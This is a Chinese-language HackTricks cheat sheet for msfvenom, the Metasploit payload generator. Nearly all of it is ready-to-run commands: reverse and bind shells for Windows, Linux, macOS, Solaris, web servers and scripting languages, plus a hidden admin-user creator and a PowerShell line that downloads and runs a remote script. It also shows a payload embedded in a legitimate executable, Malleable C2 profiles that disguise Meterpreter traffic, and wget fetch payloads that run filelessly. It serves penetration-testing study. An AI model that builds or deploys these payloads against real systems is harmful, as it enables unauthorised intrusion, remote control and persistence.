# <span class="translation-source-anchor" id="msfvenom---cheatsheet"></span>MSFVenom - 速查表

{{#include ../../banners/hacktricks-training.md}}

---

## <span class="translation-source-anchor" id="基础-msfvenom"></span><span class="translation-source-anchor" id="basic-msfvenom"></span>msfvenom 基础

`msfvenom -p <PAYLOAD> -e <ENCODER> -f <FORMAT> -i <ENCODE COUNT> LHOST=<IP>`

使用 `-a` 选择 payload 架构，使用 `--platform` 选择其目标平台。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="listing"></span>列表

```bash
msfvenom -l payloads #Payloads
msfvenom -l encoders #Encoders
```

这些命令会列出已安装框架中可用的 payload 和编码器模块。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="创建-shellcode-时的常用参数"></span><span class="translation-source-anchor" id="common-params-when-creating-a-shellcode"></span>创建 shellcode 时的常见参数

```bash
-b "\x00\x0a\x0d"
-f c
-e x86/shikata_ga_nai -i 5
EXITFUNC=thread
PrependSetuid=True #Use this to create a shellcode that will execute something with SUID
```

此处显示的标志用于选择坏字符、输出格式、编码器和编码迭代次数。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="https-meterpreter-流量塑形"></span><span class="translation-source-anchor" id="https-meterpreter-traffic-shaping"></span>HTTP(S) Meterpreter 流量整形

Metasploit 6.5 为分阶段和无阶段的反向 HTTP(S) Meterpreter payload 添加了 `MALLEABLEC2` 选项。该配置文件可以更改 URI、用户代理、请求/响应标头、连接 ID 的放置位置，以及支持的主体编码/包装方式。生成的 payload 和它的 handler 都必须加载**同一个本地配置文件**。分阶段 payload 首次请求 Meterpreter 阶段时不会进行整形，因此，如果首次请求也必须符合配置文件，建议使用无阶段 payload，例如 `windows/x64/meterpreter_reverse_https`。<sup>[[3]](#references)</sup>

```bash
msfvenom -p windows/x64/meterpreter_reverse_https \
  LHOST=10.10.10.10 LPORT=443 MALLEABLEC2=/opt/profiles/web.profile \
  -f exe -o reverse_https.exe
```

使用完全相同的 payload 和 profile 配置匹配的 handler：<sup>[[3]](#references)</sup>

```text
use exploit/multi/handler
set payload windows/x64/meterpreter_reverse_https
set LHOST 10.10.10.10
set LPORT 443
set MALLEABLEC2 /opt/profiles/web.profile
run
```

只有文档中注明已实现的指令会影响流量；不受支持的配置文件块可能解析成功，但不会产生任何效果。<sup>[[3]](#references)</sup>

## **Windows**

### <span class="translation-source-anchor" id="reverse-shell"></span>**反向 Shell**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > reverse.exe
```

### <span class="translation-source-anchor" id="bind-shell"></span>绑定 Shell

```bash
msfvenom -p windows/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f exe > bind.exe
```

### <span class="translation-source-anchor" id="create-user"></span>创建用户

```bash
msfvenom -p windows/adduser USER=attacker PASS=attacker@123 -f exe > adduser.exe
```

### CMD Shell

```bash
msfvenom -p windows/shell/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > prompt.exe
```

### <span class="translation-source-anchor" id="execute-command"></span>**执行命令**

```bash
msfvenom -a x86 --platform Windows -p windows/exec CMD="powershell \"IEX(New-Object Net.webClient).downloadString('http://IP/nishang.ps1')\"" -f exe > pay.exe
msfvenom -a x86 --platform Windows -p windows/exec CMD="net localgroup administrators shaun /add" -f exe > pay.exe
```

### <span class="translation-source-anchor" id="encoder"></span>编码器

```bash
msfvenom -p windows/meterpreter/reverse_tcp -e shikata_ga_nai -i 3 -f exe > encoded.exe
```

> **编码并非 AV 规避：**`x86/shikata_ga_nai` 之类的编码器主要用于满足坏字符限制。重复编码并不是可靠的 AV 规避技术。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="嵌入可执行文件中"></span><span class="translation-source-anchor" id="embedded-inside-executable"></span>嵌入可执行文件内部

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -x /usr/share/windows-binaries/plink.exe -f exe -o plinkmeter.exe
```

## <span class="translation-source-anchor" id="linux-payloads"></span>Linux 载荷

### <span class="translation-source-anchor" id="reverse-shell-1"></span>反向 Shell

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f elf > reverse.elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf
```

### <span class="translation-source-anchor" id="bind-shell-1"></span>绑定 Shell

```bash
msfvenom -p linux/x86/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f elf > bind.elf
```

### <span class="translation-source-anchor" id="sunos-solaris"></span>SunOS（Solaris）

```bash
msfvenom --platform=solaris --payload=solaris/x86/shell_reverse_tcp LHOST=(ATTACKER IP) LPORT=(ATTACKER PORT) -f elf -e x86/shikata_ga_nai -b '\x00' > solshell.elf
```

## <span class="translation-source-anchor" id="mac-payloads"></span>**MAC 载荷**

### <span class="translation-source-anchor" id="reverse-shell-2"></span>**反向 Shell：**

```bash
msfvenom -p osx/x86/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f macho > reverse.macho
```

### <span class="translation-source-anchor" id="bind-shell-2"></span>**绑定 Shell**

```bash
msfvenom -p osx/x86/shell_bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f macho > bind.macho
```

## <span class="translation-source-anchor" id="基于-web-的-payloads"></span><span class="translation-source-anchor" id="web-based-payloads"></span>**基于 Web 的载荷**

### **PHP**

#### <span class="translation-source-anchor" id="reverse-shell-3"></span>反向 shel**l**

```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw > shell.php
cat shell.php | pbcopy && echo '<?php ' | tr -d '\n' > shell.php && pbpaste >> shell.php
```

### ASP/x

#### <span class="translation-source-anchor" id="reverse-shell-4"></span>反向 Shell

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f asp >reverse.asp
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f aspx >reverse.aspx
```

### JSP

#### <span class="translation-source-anchor" id="reverse-shell-5"></span>反向 shell

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f raw> reverse.jsp
```

### WAR

#### <span class="translation-source-anchor" id="reverse-shell-6"></span>反向 Shell

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f war > reverse.war
```

### NodeJS

```bash
msfvenom -p nodejs/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port)
```

## <span class="translation-source-anchor" id="脚本语言-payload"></span><span class="translation-source-anchor" id="script-language-payloads"></span>**脚本语言载荷**

### **Perl**

```bash
msfvenom -p cmd/unix/reverse_perl LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.pl
```

### **Python**

```bash
msfvenom -p cmd/unix/reverse_python LHOST=(IP Address) LPORT=(Your Port) -f raw > reverse.py
```

### **Bash**

```bash
msfvenom -p cmd/unix/reverse_bash LHOST=<Local IP Address> LPORT=<Local Port> -f raw > shell.sh
```

## <span class="translation-source-anchor" id="fetch-payload-adapters"></span>获取型载荷适配器

获取型载荷会生成一条命令，让目标上可用的实用程序下载并执行底层原生载荷。它们的名称遵循 `cmd/<platform>/<fetch-protocol>/<served-payload>` 格式；可用的适配器包括 HTTP(S)、SMB 和 TFTP，下载器的选择取决于目标平台。<sup>[[2]](#references)</sup>

例如，生成一条 Linux `wget` 命令，从端口 8080 获取 x64 Meterpreter 载荷，并通过端口 4444 回连：<sup>[[2]](#references)</sup>

```bash
msfvenom -p cmd/linux/http/x64/meterpreter/reverse_tcp \
  FETCH_COMMAND=WGET FETCH_SRVHOST=10.10.10.10 FETCH_SRVPORT=8080 \
  LHOST=10.10.10.10 LPORT=4444 -f raw
```

使用相同的设置启动 **fetch 处理程序**；它会托管生成的 ELF，并启动用于所提供 Meterpreter payload 的处理程序：<sup>[[2]](#references)</sup>

```text
use payload/cmd/linux/http/x64/meterpreter/reverse_tcp
set FETCH_COMMAND WGET
set FETCH_SRVHOST 10.10.10.10
set FETCH_SRVPORT 8080
set LHOST 10.10.10.10
set LPORT 4444
to_handler
```

有用的依赖选项包括 `FETCH_PIPE=true`，可在支持的情况下生成更短的 HTTP(S) 命令；以及 `FETCH_FILELESS=shell`、`shell-search` 或 `python3.8+`，用于从匿名文件描述符执行 Linux ELF。无文件模式要求 Linux 内核版本为 3.17 或更高；请使用 `msfvenom -p <FETCH_PAYLOAD> --list-options` 检查确切的适配器，因为支持的组合各不相同。<sup>[[2]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [如何使用 msfvenom](https://github.com/rapid7/metasploit-framework/wiki/How-to-use-msfvenom/eb69bce6cf0d2ba0e876c57b87793bf31c915bb7)
- [2] [如何使用 Fetch Payloads](https://docs.metasploit.com/docs/development/developing-modules/guides/how-to-use-fetch-payloads.html)
- [3] [可变形 C2 配置文件](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter-malleable-c2-profiles.html)
{{#include ../../banners/hacktricks-training.md}}
